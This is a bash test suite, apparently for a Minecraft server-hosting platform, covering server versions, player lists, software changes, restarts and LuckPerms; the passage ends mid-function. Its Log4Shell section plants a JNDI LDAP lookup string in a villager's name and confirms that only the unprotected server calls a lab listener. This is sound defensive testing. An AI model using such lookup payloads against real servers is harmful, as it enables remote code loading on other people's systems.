# shellcheck shell=bash
# software IMAGE GROUP: every server software, version changes, player lists, Log4Shell and LuckPerms.
# GROUP is one of paper vanilla fabric forge old change jump downgrade log4shell luckperms, or: modded LOADER VERSION MOD..., or: clients VERSION...
image="$1" group="$2"
h=host1
port=25600
background=()
export LAB_HOST="$NET.11"

# What the console of each software says about itself.
declare -A marks=(
  [paper]='running paper version|running craftbukkit version .*paper'
  [purpur]='running purpur version|version git-purpur'
  [vanilla]='starting minecraft server version'
  [custom]='starting minecraft server version'
  [fabric]='with fabric loader'
  [quilt]='with quilt loader'
  [forge]='(^|[^o])forge mod load(er version|ing, version)'
  [neoforge]='neoforge mod loading, version'
)

client() { python3 "$HERE/software.py" "$@"; }

# must TITLE COMMAND... is a check that tells its caller how it ended.
must() {
  local failed=$FAIL
  check "$@"
  [ "$FAIL" -eq "$failed" ]
}

# tried TITLE COMMAND... records an outcome that the documentation leaves open.
tried() {
  local title="$1"
  shift
  if "$@" > "$OUT/last.txt" 2>&1; then
    note "worked: $title"
  else
    note "did not work: $title: $(tail -n 1 "$OUT/last.txt")"
    return 1
  fi
}

pod_field() { root "$h" "k3s kubectl -n minecraft get pod $1-0 -o jsonpath='{$2}'" 2>/dev/null; }
console_of() { root "$h" "k3s kubectl -n minecraft logs $1-0 -c minecraft --tail=40000" > "$OUT/console-$1.txt" 2>&1 || client latest_log "$1" > "$OUT/console-$1.txt" 2>&1; }
forwarding_of() { felis api main GET "/api/v1/servers/$1/status" | head -1 | jq -r .software.forwarding; }

names_itself() {
  console_of "$1"
  grep -aiE -m 3 "${marks[$2]}" "$OUT/console-$1.txt" || { head -n 40 "$OUT/console-$1.txt"; return 1; }
}

# direct SERVER opens $port on this runner as a way to the server that passes by the proxy.
direct() {
  local ip="" end=$((SECONDS + 60))
  [ -z "${tunnel:-}" ] || kill "$tunnel" 2>/dev/null
  while [ -z "$ip" ]; do
    ip="$(pod_field "$1" .status.podIP)"
    ((SECONDS < end)) || { echo "$1 has no address"; return 1; }
    [ -n "$ip" ] || sleep 2
  done
  port=$((port + 1))
  "${SSH[@]}" -N -L "127.0.0.1:$port:$ip:25565" "root@$(ip_of "$h")" > /dev/null 2>&1 &
  tunnel=$!
  disown "$tunnel"
  until (exec 3<> "/dev/tcp/127.0.0.1/$port") 2>/dev/null; do
    ((SECONDS < end)) || { echo "no way to $ip"; return 1; }
    sleep 1
  done
}

started() {
  if must "$2 starts and is ready" client up "$1" 900; then
    direct "$1"
    return 0
  fi
  console_of "$1"
  tail -n 40 "$OUT/console-$1.txt"
  client down "$1" > /dev/null 2>&1
  return 1
}

native_protocol() {
  local number
  number="$(client protocol 127.0.0.1 "$port" 2>/dev/null)"
  [[ "$number" =~ ^[0-9]+$ ]] || number=767
  echo "$number"
}

lookups_dead() { client log_has "$1" lab-after && client log_lacks "$1" 'lab-Java version'; }

# counted SERVER passes when the number was readable and the empty server stopped without the 30-second notice.
counted() {
  local conditions notices
  conditions="$(root "$h" "k3s kubectl -n minecraft get minecraftserver $1 -o json" | jq -c '[.status.conditions[]|select(.type=="PlayersCounted")]')"
  notices="$(root "$h" "k3s kubectl -n minecraft get events -o json" | jq -c --arg name "$1" '[.items[]|select(.reason=="StopNotice" and .involvedObject.name==$name)|.message]')"
  echo "$conditions $notices"
  [ "$notices" = "[]" ] && jq -e 'all(.status == "True")' <<< "$conditions"
}

# life SERVER TYPE VERSION starts a created server, visits it and stops it.
life() {
  local name="$1" type="$2" version="$3" title="$2 $3" number promised entered="" visit=must older
  started "$name" "$title" || return
  check "$title answers a ping with its own version" client answers 127.0.0.1 "$port" "$version"
  check "$title names itself in the console" names_itself "$name" "$type"
  number="$(native_protocol)"
  promised="$(forwarding_of "$name")"
  case "$type $version" in
    vanilla*|custom*|"paper 1."[89]*|"paper 1.1"[0-2]*|"forge 1.12"*) check "$title: the panel says that the player's identity is not forwarded" test "$promised" = none ;;
    paper*|purpur*) check "$title: the panel says that the player's identity is forwarded" test "$promised" = velocity ;;
    *) note "$title: forwarding is $promised" ;;
  esac
  case "$type" in quilt|forge|neoforge) visit=tried ;; esac

  if ((number >= 1 << 30)); then
    visit=tried
    check "$title: the server list shows it online" client listed "$name" any
  else
    case "$type" in
      paper|purpur|vanilla) check "$title: the server list shows it online to its own version, 1.8, 1.12.2 and 1.21.1" client listed "$name" "$number" 47 340 767 ;;
      *) check "$title: the server list shows it online to its own version" client listed "$name" "$number" ;;
    esac
  fi
  "$visit" "$title: a player enters through the proxy by the server's name" client enter "$name" LabAnna "$number" && entered=LabAnna
  if [ "$promised" = none ]; then
    "$visit" "$title: a player enters at the server itself" client enter "$name" LabBoris "$number" "$port" && entered=LabBoris
  elif [[ "$type" = p* ]] && ((number < 1 << 30)); then
    for older in 47 340 767; do
      [ "$older" -eq "$number" ] || check "$title: a client of protocol $older enters through the proxy" client enter "$name" LabAnna "$older"
    done
  fi

  # shellcheck disable=SC2016
  [[ "$version" != 1.* ]] || client typed "$name" 'say lab-${java:version}' 'say lab-after'
  must "$title stops" client down "$name" || return
  check "$title: the platform reads the number of players" counted "$name"
  check "$title saved its worlds, and no crash is on record" client ended "$name"
  [[ "$version" != 1.* ]] || check "$title: a chat line cannot make Log4j evaluate a lookup" lookups_dead "$name"
  [ -z "$entered" ] || check "$title knows the player by the promised identity" client identity "$name" "$entered"
}

# one SERVER TYPE VERSION [KEY=VALUE...]
one() {
  say "$2 $3 ${4:-}"
  must "create $2 $3 ${4:-}" client make "$@" && life "$1" "$2" "$3"
}

# catalogue TYPE OLDEST [KEY=VALUE...] runs the newest, the oldest and an unfinished version of one software.
catalogue() {
  local type="$1" oldest="$2" early
  shift 2
  check "$type is offered back to $oldest, as documented" client offers "$type" "$oldest"
  must "$type has a newest release" client newest "$type" && one "$type-new" "$type" "$(tail -n 1 "$OUT/last.txt")" "$@"
  one "$type-old" "$type" "$oldest" "$@"
  must "the catalogue answers for the unfinished versions of $type" client unfinished "$type" || return
  early="$(tail -n 1 "$OUT/last.txt")"
  if [ -n "$early" ]; then
    one "$type-early" "$type" "$early" "$@"
  else
    note "$type offers no pre-release or snapshot that runs here"
  fi
}

# lists SERVER checks whitelist and bans where the game derives ids from names; players come past the proxy.
lists() {
  local name="$1" number
  say "whitelist and bans on $name"
  started "$name" "$name" || return
  number="$(native_protocol)"
  check "without a whitelist LabCleo enters" client enter "$name" LabCleo "$number" "$port"
  check "LabDora goes on the whitelist by account source, at once" client change "$name" whitelist add LabDora lab live
  check "whitelist on" client run "$name" 'whitelist on' whitelist
  check "listed LabDora enters" client enter "$name" LabDora "$number" "$port"
  check "unlisted LabCleo is refused because of the whitelist" client refused "$name" LabCleo "$number" "$port" 'white-?list'
  check "LabCleo goes on the whitelist as a player who has joined" client change "$name" whitelist add LabCleo joined live
  check "LabCleo enters now" client enter "$name" LabCleo "$number" "$port"
  check "LabDora comes off the whitelist" client change "$name" whitelist remove LabDora listed live
  check "LabDora is refused now" client refused "$name" LabDora "$number" "$port" 'white-?list'
  check "whitelist off" client run "$name" 'whitelist off' whitelist

  check "a ban throws LabCleo out of the game" client ban_in_game "$name" LabCleo "$number" "$port"
  check "banned LabCleo is refused" client refused "$name" LabCleo "$number" "$port" banned
  check "LabDora still enters" client enter "$name" LabDora "$number" "$port"
  check "LabCleo is pardoned" client change "$name" ban pardon LabCleo listed live
  check "LabCleo enters again" client enter "$name" LabCleo "$number" "$port"
  check "a ban for LabEmil, who never came, asks to stop the server first" client ban_needs_stop "$name" LabEmil
  must "$name stops" client down "$name" || return
  check "LabEmil is banned while the server is stopped" client change "$name" ban ban LabEmil lab next_start
  started "$name" "$name" || return
  check "LabEmil is refused after the start" client refused "$name" LabEmil "$number" "$port" banned
  check "LabCleo still enters after the start" client enter "$name" LabCleo "$number" "$port"
  check "$name stops" client down "$name"
}

# becomes SERVER TYPE VERSION changes a stopped server and starts it.
becomes() {
  must "change to $2 $3" client switch "$1" "$2" "$3" && runs_as "$@"
}

runs_as() {
  started "$1" "$2 $3 after the change" || return
  check "it answers as $3" client answers 127.0.0.1 "$port" "$3"
  check "it names itself $2" names_itself "$1" "$2"
}

restarted() {
  local before now end=$((SECONDS + 240))
  before="$(pod_field "$1" .metadata.uid)"
  felis api main POST "/api/v1/servers/$1/restart" || return 1
  now="$before"
  while [ -z "$now" ] || [ "$now" = "$before" ]; do
    ((SECONDS < end)) || { echo "the old pod is still there"; return 1; }
    sleep 3
    now="$(pod_field "$1" .metadata.uid)"
  done
  client running "$1" 600
}

# appears REGEX FILE SECONDS waits for a line.
appears() {
  local end=$((SECONDS + $3))
  until grep -aqE "$1" "$2" 2>/dev/null; do
    ((SECONDS < end)) || { tail -n 20 "$2"; return 1; }
    sleep 1
  done
  grep -aE -m 3 "$1" "$2"
}

group_paper() {
  catalogue paper 1.8.8
  catalogue purpur 1.14.1
}

group_vanilla() {
  local jar=4707d00eb834b446575d89a61a11b5d548d8c001
  catalogue vanilla 1.8
  lists vanilla-new
  # These two wait for open RCON sessions when they stop.
  one vanilla-114 vanilla 1.14.4
  one vanilla-115 vanilla 1.15.2

  say "custom jar"
  check "download the server of 1.21.4" curl -fsSL -m 600 --retry 3 -o "$LAB/custom.jar" "https://piston-data.mojang.com/v1/objects/$jar/server.jar"
  check "the download is complete" sha1sum -c <<< "$jar  $LAB/custom.jar"
  must "create a server with a custom jar" client make own custom - jar=server.jar java=21 || return
  must "upload the jar" client upload own server.jar "$LAB/custom.jar" || return
  life own custom 1.21.4

  say "the chat key of an online account"
  started own "the custom jar" || return
  check "control: the server itself throws out a player whose chat key belongs to another id" client chat_key own LabBoris closed "$port"
  check "through the proxy the same player stays" client chat_key own LabAnna kept
  check "the custom jar stops" client down own
}

# legacy SERVER hands the identity over in the handshake, the way of BungeeCord.
legacy() {
  say "BungeeCord forwarding on $1"
  check "switch bungeecord on in spigot.yml" client bungeecord "$1"
  must "switch legacy forwarding on" felis task '{"action":"server-forwarding","name":"'"$1"'","params":{"server":"'"$1"'","legacy":"true"},"secrets":{},"confirmMaintenance":true}' || return
  started "$1" "$1 with BungeeCord forwarding" || return
  check "a player enters through the proxy" client enter "$1" LabAnna 340
  check "the server itself refuses a player who passes by the proxy" client refused "$1" LabBoris 340 "$port" bungeecord
  must "$1 stops" client down "$1" || return
  check "the server knows the player by the account's id" client identity "$1" LabAnna
}

group_fabric() {
  catalogue fabric 1.14
  catalogue quilt 1.14.4
}

group_forge() {
  catalogue forge 1.12.2 memory=3Gi
  catalogue neoforge 1.20.2 memory=3Gi
}

group_old() {
  local first last
  check "Paper 1.12, 1.12.1 and 1.12.2 are offered" client offers paper 1.8.8 1.12 1.12.1 1.12.2
  first="$(client build paper 1.12.2 oldest)" last="$(client build paper 1.12.2 newest)"
  one paper-a paper 1.12
  one paper-b paper 1.12.1
  one paper-c paper 1.12.2 "build=$first"
  one paper-d paper 1.12.2 "build=$last"
  lists paper-d
  legacy paper-d
}

group_change() {
  local newest number
  newest="$(client newest paper)"
  say "Paper 1.21.4 with a marked world"
  must "create Paper 1.21.4" client make swap paper 1.21.4 memory=3Gi || return
  started swap "Paper 1.21.4" || return
  check "a diamond block in each of the three dimensions" client mark swap
  check "LabAnna enters" client enter swap LabAnna 769
  check "Paper 1.21.4 stops" client down swap
  check "a change without the confirmation is refused" client unconfirmed swap purpur 1.21.4

  say "Paper to Purpur"
  becomes swap purpur 1.21.4 || return
  check "the blocks are there under Purpur" client marked swap
  check "LabAnna enters Purpur" client enter swap LabAnna 769

  say "Purpur to Paper: save while it runs, then restart"
  check "save the change while the server runs" client switch swap paper 1.21.4
  check "restart" restarted swap
  direct swap
  check "it names itself paper" names_itself swap paper
  check "the blocks are there under Paper" client marked swap
  check "Paper stops" client down swap

  say "Paper to Fabric"
  becomes swap fabric 1.21.4 || return
  check "the blocks are there under Fabric" client marked swap
  check "LabAnna enters Fabric" client enter swap LabAnna 769
  check "Fabric stops" client down swap

  say "Fabric to Paper $newest"
  becomes swap paper "$newest" || return
  number="$(native_protocol)"
  check "right after the change the list shows it online to 1.21.4, 1.8 and $newest" client listed swap 769 47 "$number"
  check "a 1.21.4 client enters Paper $newest" client enter swap LabAnna 769
  check "a $newest client enters Paper $newest" client enter swap LabAnna "$number"
  check "the blocks are there under Paper $newest" client marked swap
  check "Paper $newest stops" client down swap
  check "no stop or start on the way failed" client ended swap
  check "LabAnna kept her id" client identity swap LabAnna
}

# group_jump takes Paper over 1.19, which imports the paper.yml of older versions at its first start.
group_jump() {
  local older name
  : > "$LAB/empty.json"
  for older in 1.12.2 1.13.2 1.16.5; do
    name="jump-${older//./-}"
    say "Paper $older to 1.20.4"
    must "create Paper $older" client make "$name" paper "$older" memory=3Gi || continue
    started "$name" "Paper $older" || continue
    check "an existing account becomes an operator" client run "$name" 'op Notch'
    check "Paper $older stops" client down "$name"
    check "the operator list names the account" client operators "$name" Notch
    check "the operator list is replaced by an empty file" client upload "$name" ops.json "$LAB/empty.json"
    becomes "$name" paper 1.20.4 || continue
    check "LabAnna enters at the first start after the change" client enter "$name" LabAnna 765
    check "the server knows her by the account's id" client identity "$name" LabAnna
    check "Paper 1.20.4 stops" client down "$name"
    check "the operator list is still empty" client operators "$name"
    check "no stop or start on the way failed" client ended "$name"
  done
}

group_downgrade() {
  local newer=1.20.1 older=1.16.5 copy
  say "Forge $newer with a marked world"
  must "create Forge $newer" client make modded forge "$newer" memory=3Gi || return
  started modded "Forge $newer" || return
  check "it names itself forge" names_itself modded forge
  check "a diamond block in each of the three dimensions" client mark modded
  check "Forge $newer stops" client down modded
  must "back up before the change" client backup modded || return
  copy="$(tail -n 1 "$OUT/last.txt")"

  say "Forge $newer to $older"
  if becomes modded forge "$older"; then
    tried "the blocks are still there after the downgrade" client marked modded
    check "Forge $older stops" client down modded
    check "Forge $older ran and stopped without a crash" client ended modded
  fi

  say "the documented way back"
  must "choose Forge $newer again" client switch modded forge "$newer" || return
  must "restore the backup taken before the change" client restore modded "$copy" || return
  runs_as modded forge "$newer" || return
  check "the blocks are there after the restore" client marked modded
  check "Forge $newer stops" client down modded
}

# villager SERVER lets a villager with the lookup for a name die, and says another lookup in the chat.
villager() {
  # shellcheck disable=SC2016
  client run "$1" 'forceload add 0 0' && client run "$1" "$summon" 'summoned new' &&
    client run "$1" 'kill @e[tag=lab]' 'killed .*jndi:ldap' && client typed "$1" 'say lab-${java:version}' 'say lab-after'
}

# captured SERVER keeps the connections to the attacker that the capture has seen so far, and fails without any.
captured() {
  root "$h" 'grep -F .1389: /root/capture.txt' | tee "$OUT/lookups-$1.txt"
  [ -s "$OUT/lookups-$1.txt" ]
}

no_lookup() {
  sleep 15
  root "$h" 'pgrep -x tcpdump && test -s /root/capture.txt && ! grep -F .1389: /root/capture.txt' && [ ! -s "$LAB/lookups.txt" ]
}

sees_lookup() {
  local end=$((SECONDS + 45))
  until captured unguarded; do
    ((SECONDS < end)) || return 1
    sleep 3
  done
}

# ingame SERVER COMMAND runs a command past the platform, the way a plugin or a player with op does.
ingame() {
  root "$h" "
    password=\$(k3s kubectl -n minecraft get secret $1-rcon -o jsonpath='{.data.password}' | base64 -d)
    ip=\$(k3s kubectl -n minecraft get pod $1-0 -o jsonpath='{.status.podIP}')
    timeout 40 python3 /root/rcon.py \$ip 25575 \"\$password\" 30 '$2'"
  return 0
}

process_starts() { pod_field "$1" '.status.containerStatuses[?(@.name=="minecraft")].restartCount'; }
now_is() { felis api main GET "/api/v1/servers/$1/status" | head -1 | tee /dev/stderr | jq -e "$2"; }

# relaunched SERVER COUNT SECONDS waits until the process has started again COUNT times in the same pod and is ready.
relaunched() {
  local end=$((SECONDS + $3)) got=""
  until [ "${got:-0}" -ge "$2" ]; do
    ((SECONDS < end)) || { echo "started again ${got:-?} times"; now_is "$1" . ; return 1; }
    sleep 3
    got="$(process_starts "$1")"
  done
  client running "$1" 600
}

# hang_pack SERVER adds a data pack with a function that never ends.
hang_pack() {
  local path=world/datapacks part
  for part in "" /hang /hang/data /hang/data/hang /hang/data/hang/function; do client folder "$1" "$path$part" || return; done
  echo '{"pack":{"pack_format":61,"description":"lab"}}' > "$LAB/pack.mcmeta"
  echo 'function hang:loop' > "$LAB/loop.mcfunction"
  client upload "$1" "$path/hang/pack.mcmeta" "$LAB/pack.mcmeta" && client upload "$1" "$path/hang/data/hang/function/loop.mcfunction" "$LAB/loop.mcfunction"
}

group_restarts() {
  local kind version name
  root "$h" 'cat > /root/rcon.py' < "$HERE/rcon.py"
  for kind in "paper 1.21.4"; do
    version="${kind#* }" kind="${kind% *}"
    name="$kind-${version//./-}"
    say "$kind $version ends itself"
    must "create $kind $version" client make "$name" "$kind" "$version" || continue
    started "$name" "$kind $version" || continue
    check "restart from inside the game" ingame "$name" restart
    check "it is back by itself, in the same pod" relaunched "$name" 1 300
    check "nothing was stopped and no crash is on record" now_is "$name" '.desiredState == "Running" and (.autoStop | not) and (.lastCrash | not)'
    check "a second restart from inside the game" ingame "$name" restart
    check "it is back again" relaunched "$name" 2 300
    check "stop from inside the game" ingame "$name" stop
    check "it stays stopped" client stays_stopped "$name"
    check "the record says that the process ended normally" now_is "$name" '.desiredState == "Stopped" and .autoStop.reason == "Exited" and (.lastCrash | not)'
    [ "$version" = 1.21.4 ] || continue

  done
}

# old_hang_pack SERVER does the same for 1.12, where functions belong to the world.
old_hang_pack() {
  local part
  for part in "" /functions /functions/hang; do client folder "$1" "world/data$part" || return; done
  echo 'function hang:loop' > "$LAB/loop.mcfunction"
  client upload "$1" "world/data/functions/hang/loop.mcfunction" "$LAB/loop.mcfunction"
}

group_hangs() {
  local kind version name pack
  root "$h" 'cat > /root/rcon.py' < "$HERE/rcon.py"
  for kind in "paper 1.12.2" "purpur 1.21.4"; do
    version="${kind#* }" kind="${kind% *}" pack=hang_pack
    [ "$version" != 1.12.2 ] || pack=old_hang_pack
    name="$kind-${version//./-}"
    say "$kind $version hangs, watched by the game itself"
    must "create $kind $version" client make "$name" "$kind" "$version" || continue
    started "$name" "$kind $version" || continue
    check "it stops" client down "$name"
    check "add the endless function" "$pack" "$name"
    check "stop instead of hibernating" felis api main PATCH "/api/v1/servers/$name" '{"idleAction":"stop"}'
    started "$name" "$kind $version with its own watchdog" || continue
    check "allow endless functions" client run "$name" 'gamerule maxCommandChainLength 2147483647'
    check "do not log each command" client run "$name" 'gamerule logAdminCommands false'
    check "run it" ingame "$name" 'function hang:loop'
    check "the hang is a crash and the server is back in four minutes" client crashed_and_back "$name" Unresponsive 240
    check "it is the same pod" test "$(process_starts "$name")" = 1
    root "$h" "k3s kubectl -n minecraft logs $name-0 -c minecraft --previous" > "$OUT/hang-$name.txt" 2>&1
    check "it stops" client down "$name"
  done
}

group_log4shell() {
  local evil="\${jndi:ldap://$NET.1:1389/x}" bare="$LAB/bare" url typing java
  summon="summon minecraft:villager 0 100 0 {CustomName:'{\"text\":\"$evil\"}',NoGravity:1b,Tags:[\"lab\"]}"
  : > "$LAB/lookups.txt"
  python3 "$HERE/software.py" listen 1389 "$LAB/lookups.txt" > "$OUT/listener.log" 2>&1 &
  background+=($!)

  say "Paper 1.16.4 on a bare Java process"
  mkdir -p "$bare"
  url="$(curl -fsS -m 60 --retry 3 -A lab-check/1 https://fill.papermc.io/v3/projects/paper/versions/1.16.4/builds/416 | jq -r '.downloads["server:default"].url')"
  must "download Paper 1.16.4 build 416" curl -fsSL -m 600 --retry 3 -A lab-check/1 -o "$bare/server.jar" "$url" || return
  echo eula=true > "$bare/eula.txt"
  printf '%s\n' online-mode=false level-type=flat server-port=25700 > "$bare/server.properties"
  mkfifo "$bare/in"
  (cd "$bare" && exec "$JAVA_HOME_8_X64/bin/java" -Xmx1200M -jar server.jar nogui < in > console.txt 2>&1) &
  java=$!
  exec {typing}<> "$bare/in"
  check "it starts" appears 'Done \(' "$bare/console.txt" 300
  echo 'forceload add 0 0' >&"$typing"
  sleep 5
  echo "$summon" >&"$typing"
  sleep 3
  echo 'kill @e[tag=lab]' >&"$typing"
  check "control: without protection the villager's name makes the server call the attacker" appears . "$LAB/lookups.txt" 45
  echo stop >&"$typing"
  for _ in {1..60}; do
    kill -0 "$java" 2>/dev/null || break
    sleep 1
  done
  kill -9 "$java" 2>/dev/null
  exec {typing}>&-
  cp "$bare/console.txt" "$OUT/console-bare.txt"
  : > "$LAB/lookups.txt"

  say "Paper 1.16.4 on the platform"
  root "$h" 'command -v tcpdump || { apt-get -o DPkg::Lock::Timeout=120 install -yq tcpdump || dnf install -y -q tcpdump; }' > /dev/null 2>&1
  root "$h" 'nohup sh -c "tcpdump -lni any tcp dst port 1389 2>&1 | cat > /root/capture.txt" > /dev/null 2>&1 < /dev/null &'
  sleep 3
  check "the capture runs" root "$h" 'cat /root/capture.txt; pgrep -x tcpdump'
  must "create Paper 1.16.4" client make guarded paper 1.16.4 && started guarded "Paper 1.16.4" || return
  check "a villager named after a lookup dies" villager guarded
  check "no connection to the attacker leaves the machine" no_lookup
  check "Paper 1.16.4 stops" client down guarded
  check "a chat line with a lookup is not evaluated" lookups_dead guarded
  check "Log4j did not try the lookup" client log_lacks guarded 'looking up jndi|javax.naming'
  check "lines with a lookup stay out of the log, as documented" client log_lacks guarded 'jndi:ldap'

  say "the same jar as a custom jar, which the documentation leaves unprotected"
  must "create a server with the custom jar" client make unguarded custom - jar=server.jar java=8 || return
  must "upload the jar" client upload unguarded server.jar "$bare/server.jar" || return
  started unguarded "the custom jar" || return
  check "the same villager dies" villager unguarded
  check "control: the capture sees the lookup of an unprotected server" sees_lookup
  check "the custom jar stops" client down unguarded
}

chromium() {
  mkdir -p "$LAB/browser"
  (cd "$LAB/browser" && npm init -y && timeout 300 npm install --silent playwright@1 && timeout 600 npx playwright install --with-deps chromium)
}

same_entries() {
  client entries "$1" LabAnna > "$OUT/luckperms-$1-after.txt" && diff "$OUT/luckperms-$1-before.txt" "$OUT/luckperms-$1-after.txt"
}

# permissions TYPE FOLDER JAR_URL [unknown]: the console of some servers leaves out whether a permission is granted or denied.
permissions() {
  local type="$1" folder="$2" jar="$LAB/luckperms-$1.jar" name="perm-$1" unknown="${4:-}"
  local replaced="${unknown:+refusable}"
  say "LuckPerms on $type 26.3"
  check "download LuckPerms for $type" curl -fsSL -m 300 --retry 3 -A lab-check/1 -o "$jar" "$3"
  must "create $type 26.3" client make "$name" "$type" 26.3 || return
  check "make the folder $folder" client folder "$name" "$folder"
  check "upload LuckPerms" client upload "$name" "$folder/LuckPerms.jar" "$jar"
  started "$name" "$type 26.3 with LuckPerms" || return
  must "LabAnna enters" client enter "$name" LabAnna "$(native_protocol)" || return
  must "give LabAnna a group and four permissions in the game" client grant "$name" LabAnna || return
  check "the page receives exactly this group and these permissions" client visible "$name" LabAnna "$unknown"

  client entries "$name" LabAnna > "$OUT/luckperms-$name-before.txt"
  check "the page shows them, adds a permission and a group, and takes both back" \
    env NODE_PATH="$LAB/browser/node_modules" node "$LAB/luckperms.cjs" "$FELIS_BASE" "$name" LabAnna "$OUT/luckperms-$type" "$unknown"
  check "LuckPerms holds the same entries as before the visit to the page" same_entries "$name"

  check "undo of a new group" client undo "$name" LabAnna group add vip
  check "undo of a removed group" client undo "$name" LabAnna group remove staff
  check "undo of a new permission" client undo "$name" LabAnna permission set lab.new true
  check "undo of a new denial" client undo "$name" LabAnna permission set lab.deny false
  check "undo restores the denial that a grant replaced" client undo "$name" LabAnna permission set lab.no true "" "$replaced"
  check "undo restores the grant that a denial replaced" client undo "$name" LabAnna permission set lab.yes false "" "$replaced"
  check "undo of a removed permission" client undo "$name" LabAnna permission unset lab.yes "" "" "$replaced"
  check "undo restores the grant in one world" client undo "$name" LabAnna permission set lab.place false world_nether "$replaced"
  check "undo of a permission removed in one world" client undo "$name" LabAnna permission unset lab.place "" world_nether "$replaced"
  check "beside a temporary entry, undo is exact or not offered" client undo "$name" LabAnna permission set lab.short true "" refusable
  check "$type stops" client down "$name"
  check "$type stopped cleanly" client ended "$name"
}

group_luckperms() {
  check "headless Chromium" chromium
  cat > "$LAB/luckperms.cjs" <<'EOF'
const { chromium } = require("playwright");
const [url, server, player, out, unknown] = process.argv.slice(2);
const [YES, NO] = unknown ? ["未知", "未知"] : ["TRUE", "FALSE"];

(async () => {
  const browser = await chromium.launch();
  const context = await browser.newContext({ locale: "zh-CN", ignoreHTTPSErrors: true });
  const page = await context.newPage();
  page.setDefaultTimeout(40000);
  const button = (name) => page.getByRole("button", { name, exact: true });
  const row = (node, text) => page.locator("tr").filter({ hasText: node }).filter({ hasText: text });
  const look = async () => {
    await page.goto(`${url}/servers/${server}/luckperms`);
    const box = page.locator('input[aria-label="按名称查询玩家"]');
    await box.fill(player);
    await box.press("Enter");
    await button("移除用户组 staff").waitFor();
    await row("lab.yes", YES).waitFor();
  };
  const undo = async () => {
    await button("撤销").first().click();
    await page.getByText("操作已撤销。").first().waitFor();
  };
  try {
    await page.goto(url + "/login");
    const status = await page.evaluate(
      async () =>
        (await fetch("/api/v1/auth/password/login", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ email: "owner", password: "Tr0ub4dor&Horse#2026" }) })).status,
    );
    if (status !== 200) throw new Error("password sign-in answered " + status);
    await look();
    await row("lab.no", NO).waitFor();
    await row("lab.place", "world_nether").waitFor();
    await row("lab.short", YES).waitFor();
    await page.screenshot({ path: out + "-shown.png", fullPage: true });

    await page.locator("#lp-node-input").fill("lab.page");
    await button("添加权限").click();
    await row("lab.page", YES).waitFor();
    await undo();
    await row("lab.page", YES).waitFor({ state: "detached" });

    await page.locator("#lp-group-name").fill("vip");
    await button("添加用户组").click();
    await button("移除用户组 vip").waitFor();
    await undo();
    await button("移除用户组 vip").waitFor({ state: "detached" });

    await look();
    if (await row("lab.page", YES).count()) throw new Error("lab.page is back after a reload");
    if (await button("移除用户组 vip").count()) throw new Error("vip is back after a reload");
    console.log("shown, changed and taken back");
  } catch (e) {
    await page.screenshot({ path: out + "-failed.png", fullPage: true }).catch(() => {});
    console.log((await page.locator("body").innerText().catch(() => "")).slice(0, 1500));
    console.log(String(e));
    process.exitCode = 1;
  }
  await browser.close();
})();
EOF
  permissions paper plugins https://cdn.modrinth.com/data/Vebnzrzj/versions/kDV5uNjT/LuckPerms-Bukkit-5.5.95.jar
  permissions fabric mods https://cdn.modrinth.com/data/Vebnzrzj/versions/DzQPkkXY/LuckPerms-Fabric-5.5.85.jar unknown
}

gamer() { python3 "$HERE/modded.py" "$@"; }

# with_mods SERVER LOADER VERSION creates a server with the mods of $LAB/mods and starts it.
with_mods() {
  local file
  must "create $1" client make "$1" "$2" "$3" memory=3Gi || return
  check "make the folder mods on $1" client folder "$1" mods
  for file in "$LAB"/mods/*.jar; do
    check "upload $(basename "$file")" client upload "$1" "mods/$(basename "$file")" "$file"
  done
  must "$1 starts with its mods" client up "$1" 900 || { console_of "$1"; tail -n 60 "$OUT/console-$1.txt"; return 1; }
}

proxy_log() { root "$h" "k3s kubectl -n felis logs deploy/felis-velocity --since=$((SECONDS - began + 1))s" > "$OUT/velocity-alpha.txt" 2>&1; }

# sent_to_reconnect SECONDS waits until the proxy has the player connect again.
sent_to_reconnect() {
  local end=$((SECONDS + $1))
  until proxy_log && grep -a "has to reconnect to enter alpha" "$OUT/velocity-alpha.txt"; do
    ((SECONDS < end)) || { tail -n 30 "$OUT/velocity-alpha.txt"; return 1; }
    sleep 3
  done
}

# compared_at_login: the server compares its mods with the client's only while the client connects.
compared_at_login() {
  case "$loader $mods" in
    forge*) printf '1.13\n%s\n1.20.1\n' "$version" | sort -CV ;;
    neoforge*) [ "$version" = 1.20.2 ] ;;
    fabric*origins*) printf '1.16\n%s\n1.20.1\n' "$version" | sort -CV ;;
    *) false ;;
  esac
}

# comes_in TITLE SECONDS checks that the player gets from the waiting space into alpha, with one more connection where the mods need it.
comes_in() {
  if compared_at_login; then
    check "$1: the proxy asks $player to reconnect" sent_to_reconnect "$2"
    [ ! -e "$LAB/client/game/mods/hmc-specifics.jar" ] || check "$1: the client says so" gamer turned_away "Reconnect to enter it directly"
    gamer join "$loader" "$version" alpha.play.test
  fi
  check "$1: $player gets in" gamer inside "$player" alpha "$2"
}

# group_modded LOADER VERSION MOD... walks a real client with mods through every way into a server that needs the same mods.
group_modded() {
  local loader="$1" version="$2" mods="${*:3}" player=LabAnna began=$SECONDS
  wait "$fetching" || { check "the client and the mods are here" cat "$OUT/client-install.txt"; return; }
  with_mods alpha "$loader" "$version" || return
  must "$player's account is ready" gamer install "$loader" "$version" "$player" "$LAB/mods" || return
  if [ -e "$LAB/client/game/mods/hmc-specifics.jar" ]; then
    must "the client reaches its main menu" gamer begin "$loader" "$version" || return
  fi

  say "a running server"
  gamer join "$loader" "$version" alpha.play.test
  if ! must "$player enters alpha and stays" gamer inside "$player" alpha 300; then
    proxy_log
    grep -a "$player" "$OUT/velocity-alpha.txt" | tail -n 15
    console_of alpha
    tail -n 12 "$OUT/console-alpha.txt" | cut -c1-300
  fi
  check "alpha knows $player by the promised identity" gamer identity "$player" alpha

  say "a restart while the player is on"
  began=$SECONDS
  check "alpha restarts" restarted alpha
  if ! must "$player is back on alpha without connecting again" gamer inside "$player" alpha 240; then
    proxy_log
    grep -a "$player\|Felis" "$OUT/velocity-alpha.txt" | tail -n 15
  fi

  say "a stopped server"
  gamer leave
  check "alpha stops" client down alpha
  [ ! -e "$LAB/client/game/mods/hmc-specifics.jar" ] || check "the client reaches its main menu again" gamer begin "$loader" "$version"
  began=$SECONDS
  gamer join "$loader" "$version" alpha.play.test
  comes_in "after the start" 600

  say "the account link"
  gamer leave
  check "players must link their account" gamer entry true
  [ ! -e "$LAB/client/game/mods/hmc-specifics.jar" ] || check "the client reaches its main menu once more" gamer begin "$loader" "$version"
  began=$SECONDS
  gamer join "$loader" "$version" alpha.play.test
